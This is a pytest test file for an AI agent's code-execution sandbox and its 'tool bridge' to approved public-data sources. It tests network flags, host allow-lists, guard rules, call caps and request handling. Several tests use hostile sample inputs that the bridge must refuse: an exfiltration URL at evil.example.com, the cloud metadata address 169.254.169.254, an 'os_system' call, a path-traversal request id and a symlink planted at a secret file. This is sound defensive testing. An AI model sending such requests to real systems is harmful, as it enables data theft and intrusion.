"""The sandbox's two ways to public data: a network flag (measurement only) and the tool bridge.

Nothing here reaches the network. The bridge's host side is driven directly or with stub
handlers, and the client runs as real Python against the two directories, through the local
backend, so the request/answer protocol is exercised end to end.
"""
import inspect
import json
import os
import subprocess
import sys
import uuid
from pathlib import Path

import pytest

from agent_runtime import tool_bridge, turn_log
from agent_runtime.code_execution import (DockerCodeExecutor, LocalSubprocessExecutor,
                                          exec_network, sandbox_capability_note)


@pytest.fixture(autouse=True)
def _env(monkeypatch, tmp_path):
    for name in ("AGENT_CODE_EXEC_NETWORK", "AGENT_CODE_BRIDGE", "AGENT_MODE",
                 "AGENT_CODE_BRIDGE_HOSTS", "AGENT_CODE_BRIDGE_MAX_CALLS",
                 "AGENT_CODE_BRIDGE_MAX_FETCHES"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("AGENT_FILE_STORAGE_ROOT", str(tmp_path / "store"))


def _net(argv):
    return argv[argv.index("--network") + 1]


# --------------------------------------------------------------------------- network flag

def test_network_flag_is_off_by_default_and_refused_outside_local_or_dev(monkeypatch):
    assert exec_network() is None
    monkeypatch.setenv("AGENT_CODE_EXEC_NETWORK", "1")
    assert exec_network() is None, "AGENT_MODE unset must not count as dev"
    for mode in ("token", "demo"):
        monkeypatch.setenv("AGENT_MODE", mode)
        assert exec_network() is None
    for mode in ("local", "dev"):
        monkeypatch.setenv("AGENT_MODE", mode)
        assert exec_network() == "bridge"
    monkeypatch.setenv("AGENT_CODE_EXEC_NETWORK", "egress-log")
    assert exec_network() == "egress-log"
    monkeypatch.setenv("AGENT_CODE_EXEC_NETWORK", "host --privileged")
    assert exec_network() is None


def test_network_flag_changes_only_the_run_phase_network(monkeypatch):
    ex = DockerCodeExecutor(image="img:test")
    before = ex.build_argv(Path("/tmp/work"), "n")
    install_before = ex.build_install_argv(Path("/tmp/work"), ["numpy"], "p")
    monkeypatch.setenv("AGENT_MODE", "local")
    monkeypatch.setenv("AGENT_CODE_EXEC_NETWORK", "1")
    after = ex.build_argv(Path("/tmp/work"), "n")
    assert _net(before) == "none" and _net(after) == "bridge"
    i = after.index("--network")
    assert before[:i] + before[i + 2:] == after[:i] + after[i + 2:], "nothing else may change"
    assert ex.build_install_argv(Path("/tmp/work"), ["numpy"], "p") == install_before


def test_the_model_is_told_only_what_is_on(monkeypatch):
    assert sandbox_capability_note() == ""
    monkeypatch.setenv("AGENT_CODE_EXEC_NETWORK", "1")
    assert sandbox_capability_note() == "", "a refused flag is not announced"
    monkeypatch.setenv("AGENT_MODE", "local")
    assert "HAS outbound network" in sandbox_capability_note()
    monkeypatch.delenv("AGENT_CODE_EXEC_NETWORK")
    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    note = sandbox_capability_note()
    assert "iguide_bridge" in note and "HAS outbound" not in note
    assert "router.project-osrm.org" in note and "planetarycomputer.microsoft.com" in note


def test_execute_code_description_carries_the_note(monkeypatch):
    from agent_runtime.langchain_exec_tools import make_code_execution_tools

    plain = make_code_execution_tools()[0].description
    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    bridged = make_code_execution_tools()[0].description
    assert "iguide_bridge" not in plain and "iguide_bridge" in bridged


# --------------------------------------------------------------------------- docker mounts

def test_bridge_mounts_keep_the_run_offline_and_the_answers_read_only(tmp_path):
    argv = DockerCodeExecutor(image="img:test").build_argv(
        Path("/tmp/work"), "n", bridge_dir=tmp_path / "b")
    joined = " ".join(argv)
    assert _net(argv) == "none"
    assert f"{tmp_path}/b/in:/bridge/in:rw" in joined
    assert f"{tmp_path}/b/out:/bridge/out:ro" in joined
    py = next(a for a in argv if a.startswith("PYTHONPATH="))
    assert py.endswith(":/bridge/out")
    assert "IGUIDE_BRIDGE=/bridge" in argv


# --------------------------------------------------------------------------- end to end

def _store_file(tmp_path, name, text):
    from agent_runtime.file_store import create_output_file_from_path

    src = tmp_path / name
    src.write_text(text)
    return create_output_file_from_path(str(src), filename=name)


def test_code_calls_a_capability_and_reads_the_file_it_returns(monkeypatch, tmp_path):
    rec = _store_file(tmp_path, "tracts.geojson", '{"type": "FeatureCollection", "features": []}')
    asked = []

    def stub_fetch(url, filename=None):
        asked.append(url)
        return {"ok": True, "file_id": rec["file_id"], "filename": rec["filename"],
                "source": url}

    monkeypatch.setitem(tool_bridge.DEFAULT_HANDLERS, "fetch_public_data", stub_fetch)
    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    code = (
        "from iguide_bridge import fetch_public_data\n"
        "r = fetch_public_data('https://tigerweb.geo.census.gov/x?f=geojson')\n"
        "print(open(r['path']).read())\n"
        "print('SOURCE', r['source'])\n")
    res = LocalSubprocessExecutor().execute(code, timeout=60, bridged=True)
    assert res.ok, res.stderr
    assert '"FeatureCollection"' in res.stdout and "SOURCE https://tigerweb" in res.stdout
    assert asked == ["https://tigerweb.geo.census.gov/x?f=geojson"]
    [call] = res.bridge_calls
    assert call["name"] == "fetch_public_data" and call["ok"] is True
    assert call["result"]["source"].startswith("https://tigerweb")
    assert res.to_dict()["bridge_calls"] == res.bridge_calls


def test_a_refusal_raises_in_the_code_and_is_recorded(monkeypatch):
    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    code = (
        "from iguide_bridge import fetch_public_data, BridgeError\n"
        "try:\n"
        "    fetch_public_data('https://evil.example.com/steal?d=secret')\n"
        "except BridgeError as e:\n"
        "    print('REFUSED', e)\n")
    res = LocalSubprocessExecutor().execute(code, timeout=60, bridged=True)
    assert res.ok, res.stderr
    assert "REFUSED" in res.stdout and "not an approved source" in res.stdout
    [call] = res.bridge_calls
    assert call["ok"] is False and "not an approved source" in call["result"]["error"]


def test_no_bridge_no_module(monkeypatch):
    res = LocalSubprocessExecutor().execute("import iguide_bridge", timeout=30, bridged=True)
    assert not res.ok and "iguide_bridge" in res.stderr
    assert res.bridge_calls == []


# --------------------------------------------------------------------------- host policy

def _server(tmp_path, **kw):
    srv = tool_bridge.BridgeServer(tmp_path / "bridge", container_root="/bridge", **kw)
    srv.prepare()
    return srv


def _request(srv, name, rid="a" * 32, **args):
    (srv.inbox / f"{rid}.req").write_text(json.dumps({"id": rid, "name": name, "args": args}))
    srv.serve_pending()
    return json.loads((srv.out / "resp" / f"{rid}.json").read_text())


def test_fetch_policy_is_the_agents_own(tmp_path):
    srv = _server(tmp_path, record=False)
    assert "not an approved source" in _request(
        srv, "fetch_public_data", url="https://example.com/a")["error"]
    assert "only https" in _request(
        srv, "fetch_public_data", rid="b" * 32, url="http://tigerweb.geo.census.gov/a")["error"]
    assert "IP address" in _request(
        srv, "fetch_public_data", rid="c" * 32, url="https://169.254.169.254/latest/")["error"]
    long = "https://tigerweb.geo.census.gov/q?x=" + "A" * 3000
    assert "2048 characters" in _request(srv, "fetch_public_data", rid="d" * 32, url=long)["error"]


def test_unknown_functions_and_arguments_are_refused(tmp_path):
    srv = _server(tmp_path, handlers={"echo": lambda text: {"ok": True, "text": text}},
                  record=False)
    assert "unknown function" in _request(srv, "os_system", cmd="id")["error"]
    assert "takes no argument" in _request(srv, "echo", rid="b" * 32, text="x", shell=1)["error"]
    assert _request(srv, "echo", rid="c" * 32, text="hi") == {"ok": True,
                                                              "result": {"ok": True, "text": "hi"}}


def test_call_cap(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENT_CODE_BRIDGE_MAX_CALLS", "2")
    srv = _server(tmp_path, handlers={"echo": lambda: {"ok": True}}, record=False)
    assert _request(srv, "echo", rid="a" * 32)["ok"]
    assert _request(srv, "echo", rid="b" * 32)["ok"]
    assert "at most 2 bridge calls" in _request(srv, "echo", rid="c" * 32)["error"]


def test_a_symlinked_or_special_request_is_never_read(tmp_path):
    secret = tmp_path / "host_secret.json"
    secret.write_text(json.dumps({"id": "a" * 32, "name": "echo", "args": {"text": "SECRET"}}))
    seen = []
    srv = _server(tmp_path, handlers={"echo": lambda text: seen.append(text) or {"ok": True}},
                  record=False)
    os.symlink(secret, srv.inbox / ("a" * 32 + ".req"))
    srv.serve_pending()
    answer = json.loads((srv.out / "resp" / ("a" * 32 + ".json")).read_text())
    assert answer["ok"] is False and seen == []
    assert "SECRET" not in json.dumps(answer)
    assert secret.exists(), "the target of a planted link is not touched"
    os.mkfifo(srv.inbox / ("b" * 32 + ".req"))
    srv.serve_pending()                        # must not block on the FIFO
    assert json.loads((srv.out / "resp" / ("b" * 32 + ".json")).read_text())["ok"] is False


def test_a_malformed_request_id_gets_no_file_written(tmp_path):
    srv = _server(tmp_path, handlers={"echo": lambda: {"ok": True}}, record=False)
    (srv.inbox / "..%2f..%2fx.req").write_text(json.dumps({"name": "echo", "args": {}}))
    srv.serve_pending()
    assert list((srv.out / "resp").iterdir()) == []


def test_calls_are_recorded_as_tool_calls_of_the_turn(tmp_path):
    log = turn_log.new_log()
    token = turn_log._ACTIVE.set(log)
    try:
        srv = _server(tmp_path, handlers={
            "admin_boundary": lambda area, state=None: {"ok": True, "source": "US Census TIGERweb",
                                                        "feature_count": 48}})
        _request(srv, "admin_boundary", area="Champaign County", state="IL")
    finally:
        turn_log._ACTIVE.reset(token)
    view = log.artifacts_view()
    assert [c["name"] for c in view["tool_calls"]] == ["admin_boundary"]
    assert view["tool_calls"][0]["args"] == {"area": "Champaign County", "state": "IL"}
    assert '"feature_count": 48' in view["tool_results"][0]["content"]


def test_sources_line_names_data_fetched_through_the_bridge():
    from agent_runtime import source_catalog

    run = {"ok": True, "bridge_calls": [
        {"name": "fetch_public_data", "ok": True,
         "args": {"url": "https://router.project-osrm.org/route/v1/driving/1,2;3,4"},
         "result": {"source": "https://router.project-osrm.org/route/v1/driving/1,2;3,4"}},
        {"name": "dem_for_region", "ok": True, "args": {"bbox": [0, 0, 1, 1]}, "result": {}},
        {"name": "overpass_search", "ok": False, "args": {}, "result": {"error": "x"}}]}
    names = [n[0] for _, n in source_catalog.source_of("execute_code", {"code": ""}, run)]
    assert names == ["OSRM public router (OpenStreetMap roads)", "USGS 3DEP"]


def test_overpass_pages_past_the_cap_by_splitting_the_box(monkeypatch):
    from rag_pipeline.search import overpass as ov

    # 1,600 buildings on a 40 x 40 grid, plus one long way that every tile returns.
    world = [(i, (0.0125 + (i % 40) / 40, 0.0125 + (i // 40) / 40)) for i in range(1600)]

    def fake(feature, place=None, bbox=None, limit=500, max_limit=500):
        w, s_, e, n = bbox
        inside = [{"osm_type": "node", "osm_id": i, "geometry": {"type": "Point",
                                                                  "coordinates": [x, y]}}
                  for i, (x, y) in world if w <= x < e and s_ <= y < n]
        inside.append({"osm_type": "way", "osm_id": 1, "geometry": {"type": "Point",
                                                                     "coordinates": [0, 0]}})
        return {"query": {"osm_filter": "building"}, "count": len(inside[:limit]),
                "features": inside[:limit]}

    monkeypatch.setattr(ov, "overpass_search", fake)
    monkeypatch.setattr(tool_bridge, "_OVERPASS_PAGE", 500)
    out = tool_bridge._overpass_handler("building", bbox=[0, 0, 1, 1])
    assert out["complete"] is True and out["splits"] == 1 and out["tiles"] == 5
    assert out["count"] == 1601, "every building once, the shared way once"
    fc = json.loads(Path(__import__("agent_runtime.file_store", fromlist=["x"])
                         .resolve_file_id(out["file_id"])).read_text())
    assert len(fc["features"]) == 1601


def test_overpass_says_when_it_is_not_everything(monkeypatch):
    from rag_pipeline.search import overpass as ov

    monkeypatch.setenv("AGENT_CODE_BRIDGE_OSM_TILES", "3")
    monkeypatch.setattr(tool_bridge, "_OVERPASS_PAGE", 500)
    monkeypatch.setattr(ov, "overpass_search", lambda feature, bbox=None, limit=500, place=None,
                        max_limit=500: {
        "count": 500, "features": [{"osm_type": "way", "osm_id": hash(tuple(bbox)) + i,
                                    "geometry": {"type": "Point", "coordinates": [0, 0]}}
                                   for i in range(500)]})
    out = tool_bridge._overpass_handler("building", bbox=[0, 0, 1, 1])
    assert out["complete"] is False and "NOT every feature" in out["warning"]


def test_the_client_needs_only_the_standard_library(tmp_path):
    path = tmp_path / "iguide_bridge.py"
    path.write_text(tool_bridge.CLIENT_SOURCE)
    probe = ("import sys; sys.path.insert(0, %r); import iguide_bridge; "
             "print(sorted(m for m in sys.modules if m.split('.')[0] in "
             "('requests', 'urllib3', 'socket', 'http')))" % str(tmp_path))
    out = subprocess.run([sys.executable, "-I", "-c", probe], capture_output=True, text=True)
    assert out.returncode == 0, out.stderr
    assert "requests" not in out.stdout and "http" not in out.stdout


def test_overpass_asks_for_more_than_its_own_500_and_retries_then_splits(monkeypatch):
    from rag_pipeline.search import overpass as ov

    monkeypatch.setattr(tool_bridge, "_OVERPASS_RETRY_S", 0)
    asked = []

    def flaky(feature, place=None, bbox=None, limit=500, max_limit=500):
        asked.append((tuple(bbox), limit, max_limit))
        if (bbox[2] - bbox[0]) > 0.6:            # the whole box always times out
            return {"error": "overpass_failed", "message": "504", "features": [], "count": 0}
        return {"count": 1, "features": [{"osm_type": "node", "osm_id": hash(tuple(bbox)),
                                          "geometry": {"type": "Point", "coordinates": [0, 0]}}]}

    monkeypatch.setattr(ov, "overpass_search", flaky)
    out = tool_bridge._overpass_handler("building", bbox=[0, 0, 1, 1])
    assert asked[0][1] == asked[0][2] == tool_bridge._OVERPASS_PAGE > 500
    assert [a[0] for a in asked[:2]] == [(0, 0, 1, 1)] * 2, "one retry of the same box first"
    assert out["complete"] is True and out["count"] == 4 and out["retries"] == 2


def test_overpass_gives_up_without_a_partial_answer(monkeypatch):
    from rag_pipeline.search import overpass as ov

    monkeypatch.setattr(tool_bridge, "_OVERPASS_RETRY_S", 0)
    monkeypatch.setattr(ov, "overpass_search", lambda feature, place=None, bbox=None, limit=500,
                        max_limit=500: {"error": "overpass_failed", "message": "504",
                                        "features": [], "count": 0})
    with pytest.raises(tool_bridge.Refused, match="no partial result"):
        tool_bridge._overpass_handler("building", bbox=[0, 0, 1, 1])


def test_the_same_call_in_a_later_run_is_answered_without_running_again(tmp_path, monkeypatch):
    monkeypatch.setattr(tool_bridge, "_MEMO", {})
    runs = []

    def handler(text):
        runs.append(text)
        return {"ok": True, "text": text}

    first = tool_bridge.BridgeServer(tmp_path / "a", handlers={"echo": handler}, record=False,
                                     session="conv-1")
    first.prepare()
    assert _request(first, "echo", text="x")["result"]["text"] == "x"
    second = tool_bridge.BridgeServer(tmp_path / "b", handlers={"echo": handler}, record=False,
                                      session="conv-1")
    second.prepare()
    again = _request(second, "echo", text="x")["result"]
    assert again["repeat_of_earlier_call"] is True and runs == ["x"]
    other = tool_bridge.BridgeServer(tmp_path / "c", handlers={"echo": handler}, record=False,
                                     session="conv-2")
    other.prepare()
    _request(other, "echo", text="x")
    assert runs == ["x", "x"], "another conversation never shares an answer"


def test_sentinel2_values_are_described_where_the_code_and_the_answer_read_them(monkeypatch):
    """T08L read L2A DNs as reflectance and answered 0.549 and 0.558 where 0.80 is right: the
    STAC items declare no offset, so the meaning of a pixel has to be said where it is fetched."""
    from agent_runtime import source_catalog

    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    note = tool_bridge.model_note()
    for fact in ("(DN - 1000) / 10000", "s2:processing_baseline", "04.00", "0 is nodata", "NDVI"):
        assert fact in note, fact
    pc = next(s for s in source_catalog.CATALOG if s.id == "planetary_computer")
    assert "(DN - 1000) / 10000" in pc.line(), "the peers' brief"
    assert "(DN - 1000) / 10000" in source_catalog._statement(pc), "the Sources line"
    other = next(s for s in source_catalog.CATALOG if s.id == "osm_overpass")
    assert "values" not in other.line() and "10000" not in source_catalog._statement(other)


def test_bridge_calls_record_their_lineage_within_the_run(tmp_path, monkeypatch):
    """Stage 56 (PR #115): a bridge call sits within the run that made it, its
    handler's hooks record against it, the run reads the file it hands back, and every
    execute_code call cites the host notes. Skipped on a tree without agent_runtime.lineage."""
    lineage = pytest.importorskip("agent_runtime.lineage")
    from agent_runtime.file_store import create_output_file_from_path

    def stub_fetch(url, filename=None):
        lineage.record_source(url=url)
        src = tmp_path / "scene.tif"
        src.write_text("pixels")
        rec = create_output_file_from_path(str(src), filename="scene.tif")
        return {"ok": True, "file_id": rec["file_id"], "filename": rec["filename"], "source": url}

    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    g = lineage.Graph()
    url = "https://planetarycomputer.microsoft.com/api/data/v1/item/bbox/0,0,1,1.tif"
    try:
        with lineage.bind(g), lineage.calling("run1", "execute_code"):
            tool_bridge.model_note()
            assert "bridge:planetarycomputer.microsoft.com" in lineage.tool_notes("execute_code")
            srv = _server(tmp_path, record=False, handlers={"fetch_public_data": stub_fetch})
            _request(srv, "fetch_public_data", url=url)
    finally:
        lineage.register_tool_notes("execute_code", {})
    [bridge_call] = [n["call_id"] for n in g.nodes.values()
                     if n["type"] == "call" and n["call_id"].startswith("bridge_")]
    assert (f"call:{bridge_call}", lineage.WITHIN, "call:run1") in g.edges
    [fid] = [n["file_id"] for n in g.nodes.values() if n["type"] == "artifact"]
    assert g.producer(fid) == bridge_call
    assert ("call:run1", lineage.READ, f"artifact:{fid}") in g.edges
    hosts = [s.get("names", [None])[0] for s in g.sources_upstream(["run1"])]
    assert any("planetarycomputer" in str(h) or "Planetary Computer" in str(h) for h in hosts)


def _egress_run(hosts, exit_code=0):
    """A run's result as `execute_code` returns it, with the proxy's own note on stderr."""
    from gateway.egress import log

    note = log.note_for_run([{"host": h, "allowed": True, "code": 200, "run": "r1"} for h in hosts])
    return {"exit_code": exit_code, "stdout": "110.02", "stderr": "warning\n" + note}


def test_the_sources_line_names_what_the_code_fetched_through_the_egress_proxy():
    """Stage 304: on the server (egress A) neither arm's Sources line named a host the code
    fetched from, because the line read only the tool bridge's record; the proxy's note was on
    stderr. Catalogued hosts read as their entry, others as the host, registries not at all."""
    from agent_runtime import source_catalog

    run = _egress_run(["pypi.org", "api.census.gov", "api.censusreporter.org",
                       "planetarycomputer.microsoft.com", "sentinel2l2a01.blob.core.windows.net",
                       "api.weather.gov", "files.pythonhosted.org"])
    got = source_catalog.source_of("execute_code", {"code": ""}, json.dumps(run))
    statements = [s for s, _ in got]
    census = next(s for s in source_catalog.CATALOG if s.id == "census_data")
    pc = next(s for s in source_catalog.CATALOG if s.id == "planetary_computer")
    assert source_catalog._statement(census) in statements
    assert statements.count(source_catalog._statement(pc)) == 1, "two hosts of one source, named once"
    assert "api.weather.gov (fetched by the code)" in statements
    assert not any("pypi" in s or "pythonhosted" in s for s in statements)
    line = source_catalog.sources_line("I = 0.597.", source_catalog.sources_of(
        [({"args": {"code": ""}}, {"name": "execute_code", "tool_call_id": "c1",
                                   "content": json.dumps(run)})]))
    assert "api.weather.gov (fetched by the code)" in line and census.name in line


def test_a_run_with_no_egress_note_adds_no_source_and_other_tools_ignore_the_note():
    from agent_runtime import source_catalog

    assert source_catalog.source_of("execute_code", {"code": ""},
                                    json.dumps({"exit_code": 0, "stdout": "", "stderr": ""})) == []
    assert not any("weather" in s for s, _ in source_catalog.source_of(
        "web_search", {}, json.dumps(_egress_run(["api.weather.gov"]))))


# ---------------------------------------------------------------------------------------------
# A call that code makes is held to what a call of the model's is (stage 377)
# ---------------------------------------------------------------------------------------------

DOWNLOADS = {"id": "downloads", "kind": "tool", "tool": "fetch_public_data",
             "if": {"url": {"host_not_in": ["census.gov"]}}, "then": "deny", "reason": "Only Census data here."}
TRACTS = {"id": "tracts", "kind": "tool", "tool": "admin_boundary",
          "if": {"subdivide": {"eq": "tracts"}}, "then": "ask", "reason": "A large download. Go ahead?"}
NO_OSM = {"id": "no-osm", "kind": "tool", "tool": "overpass_search", "then": "deny", "reason": "No OpenStreetMap here."}


@pytest.fixture()
def bridge(monkeypatch, tmp_path):
    """A run's bridge with the real five functions, none of which does its work: ``ran`` says which were reached."""
    ran = []
    for name in tool_bridge.DEFAULT_HANDLERS:
        def stub(name=name, **args):
            ran.append(name)
            return {"ok": True, "did": name}
        stub.__signature__ = inspect.signature(tool_bridge.DEFAULT_HANDLERS[name])
        monkeypatch.setitem(tool_bridge.DEFAULT_HANDLERS, name, stub)
    monkeypatch.setattr(tool_bridge, "_MEMO", {})
    srv = _server(tmp_path, session="conv-1")
    srv.ran = ran
    srv.ask = lambda name, **args: _request(srv, name, rid=uuid.uuid4().hex, **args)
    return srv


@pytest.fixture()
def rule(monkeypatch, tmp_path):
    from agent_runtime import rules

    def apply(*wanted):
        path = tmp_path / f"rules_{uuid.uuid4().hex}.json"
        path.write_text(json.dumps(list(wanted)))
        monkeypatch.setenv(rules.FILE_ENV, str(path))

    yield apply
    rules._DEPLOYMENT.update(path=None, rules=[])


@pytest.fixture()
def turn():
    log = turn_log.new_log()
    token = turn_log._ACTIVE.set(log)
    yield log
    turn_log._ACTIVE.reset(token)


def test_a_guard_holds_for_a_call_that_code_makes(bridge, rule, turn):
    rule(DOWNLOADS)
    said = bridge.ask("fetch_public_data", url="https://nationalmap.gov/x")
    assert not said["ok"] and "Only Census data here." in said["error"] and bridge.ran == []
    assert bridge.ask("fetch_public_data", url="https://census.gov/x")["ok"] and bridge.ran == ["fetch_public_data"]
    # The turn's record has both, as it has every call, and a later question of the turn's names the refusal.
    results = [json.loads(r["content"])["ok"] for r in turn.artifacts_view()["tool_results"]]
    assert results == [False, True] and "Only Census data here." in turn.refused_calls[0]


def test_code_is_told_why_its_call_did_not_run(rule, monkeypatch):
    rule(DOWNLOADS)
    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    res = LocalSubprocessExecutor().execute(
        "from iguide_bridge import fetch_public_data\nfetch_public_data('https://nationalmap.gov/x')\n", timeout=60, bridged=True)
    assert not res.ok and "BridgeError" in res.stderr and "Only Census data here." in res.stderr


def test_a_call_that_needs_approval_is_not_made_from_code(bridge, rule, turn):
    from agent_runtime import ask_user

    rule(TRACTS)
    said = bridge.ask("admin_boundary", area="Champaign County", state="IL", subdivide="tracts")
    assert not said["ok"] and bridge.ran == [] and ask_user.pending() is None
    assert "the user's approval" in said["error"] and "tool call of your own" in said["error"]
    assert bridge.ask("admin_boundary", area="Champaign County", state="IL")["ok"]


def test_what_is_said_about_overpass_search_holds_for_the_raw_query(bridge, rule):
    rule(NO_OSM)
    for name, args in (("overpass_search", {"feature": "school"}), ("overpass_query", {"query": "node(1);out;"})):
        assert "No OpenStreetMap here." in bridge.ask(name, **args)["error"], name
    assert bridge.ran == []


def test_an_earlier_answer_is_not_given_past_a_guard(bridge, rule):
    asked = {"area": "Champaign County", "state": "IL", "subdivide": "tracts"}
    assert bridge.ask("admin_boundary", **asked)["ok"]
    assert bridge.ask("admin_boundary", **asked)["result"]["repeat_of_earlier_call"]
    rule({**TRACTS, "then": "deny"})
    assert not bridge.ask("admin_boundary", **asked)["ok"]


def _registry(monkeypatch, *more, without=()):
    from agent_runtime import plugins
    from agent_runtime.plugins.builtin import builtin_plugins

    registry = plugins.PluginRegistry([*[p for p in builtin_plugins() if p.id not in without], *more])
    monkeypatch.setattr(plugins, "registry", lambda: registry)


def test_a_guard_that_fails_lets_nothing_through(bridge, monkeypatch):
    from agent_runtime import plugins

    def broken(call, ctx):
        raise RuntimeError("no answer")

    _registry(monkeypatch, plugins.Plugin(id="broken_guard", peers={"analyze", "code"}, order=990, before_tool=broken,
                                          about="a guard added for this test"))
    assert "could not be completed" in bridge.ask("dem_for_region", lon=-88.2, lat=40.1)["error"] and bridge.ran == []


CALLS = {"fetch_public_data": {"url": "https://census.gov/x"}, "overpass_search": {"feature": "school"},
         "overpass_query": {"query": "node(1);out;"}, "admin_boundary": {"area": "Urbana"},
         "dem_for_region": {"lon": -88.2, "lat": 40.1}}


@pytest.mark.parametrize("how", ["switched off by the user", "left out of the deployment"])
@pytest.mark.parametrize("off, gone", [("terrain", ["dem_for_region"]), ("osm", ["overpass_search", "overpass_query"])])
def test_a_function_goes_with_the_tools_it_belongs_to(bridge, monkeypatch, how, off, gone):
    from agent_runtime import plugin_prefs

    if how.startswith("switched"):
        monkeypatch.setattr(plugin_prefs, "switched_off_for_turn", lambda: frozenset({off}))
    else:
        _registry(monkeypatch, without=(off,))
    refused = [name for name, args in CALLS.items() if not bridge.ask(name, **args)["ok"]]
    assert refused == gone and not set(bridge.ran) & set(gone)
    note = tool_bridge.model_note()
    assert [name for name in CALLS if f"{name}(" not in note] == gone
    imported = note.split("from iguide_bridge import ")[1].split("`")[0].split(", ")
    assert sorted(imported) == sorted(set(CALLS) - set(gone)), "the line that the model copies"
    assert not any(name in bridge.ask(gone[0], **CALLS[gone[0]])["error"].split("The code can call")[1] for name in gone)


def test_with_none_of_its_tools_the_bridge_is_not_spoken_of(monkeypatch):
    from agent_runtime import plugin_prefs

    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    monkeypatch.setattr(plugin_prefs, "switched_off_for_turn",
                        lambda: frozenset({"terrain", "osm", "admin_boundary", "public_data"}))
    assert sandbox_capability_note() == ""


def test_each_function_belongs_to_a_tool_that_takes_the_same_arguments(monkeypatch):
    """So a rule about an argument of the tool's means the same when code makes the call."""
    from agent_runtime import plugins
    from agent_runtime.plugins.builtin import builtin_plugins

    monkeypatch.setenv("AGENT_PUBLIC_FETCH", "1")
    loaded = {p.id: p for p in builtin_plugins()}
    in_code = {name: set(inspect.signature(fn).parameters) for name, fn in tool_bridge.DEFAULT_HANDLERS.items()}
    assert set(tool_bridge.BELONGS_TO) == set(in_code) == set(CALLS)
    for name, (plugin, tool) in tool_bridge.BELONGS_TO.items():
        [bound] = [t for t in loaded[plugin].tools(plugins.TurnContext(peer="analyze")) if t.name == tool]
        if name == tool:
            assert in_code[name] - set(bound.args) <= {"max_features", "debug"}, name


def test_only_the_agents_own_code_gets_the_bridge(monkeypatch, tmp_path):
    """A user's tool, its tests and its guard reach only what the package declares (stage 254), and so does code
    that the host writes: whoever wants the bridge for a run asks for it."""
    from agent_runtime import sandboxed_plugins as sp
    from agent_runtime.langchain_exec_tools import make_code_execution_tools

    monkeypatch.setenv("AGENT_CODE_BRIDGE", "1")
    runs = []

    class Executor(LocalSubprocessExecutor):
        def execute(self, code, **kwargs):
            runs.append(kwargs)
            return super().execute(code, **kwargs)

    monkeypatch.setattr(sp, "_executor", Executor)
    files = {"plugin.json": json.dumps({"name": "fetcher", "description": "Fetches.", "license": "MIT", "tool": {
                 "name": "fetcher_tool", "description": "Fetches a page.", "parameters": {}}}).encode(),
             "tool.py": b"def run(args, files):\n    import iguide_bridge\n    return {'has': 'the bridge'}\n",
             "tests.json": b'[{"name": "one", "args": {}, "expect": {"has": "the bridge"}}]'}
    assert "No module named 'iguide_bridge'" in json.dumps(sp.run_tests(files))
    made = sp.make_tool({"id": "x", "name": "fetcher", "author": "alice"}, files, None)
    assert "No module named 'iguide_bridge'" in made.invoke({})
    guard = {**files, "tool.py": b"def before_tool(call):\n    import iguide_bridge\n    return {'decision': 'allow'}\n"}
    ok, _, error = sp.run_hook({"name": "fetcher"}, guard, "before_tool", {"name": "t", "args": {}}, timeout=60)
    assert not ok and "No module named 'iguide_bridge'" in error
    [execute_code] = [t for t in make_code_execution_tools(executor=Executor()) if t.name == "execute_code"]
    assert json.loads(execute_code.invoke({"code": "import iguide_bridge\nprint('there')"}))["stdout"].strip() == "there"
    assert [bool(r.get("bridged")) for r in runs] == [False, False, False, True]
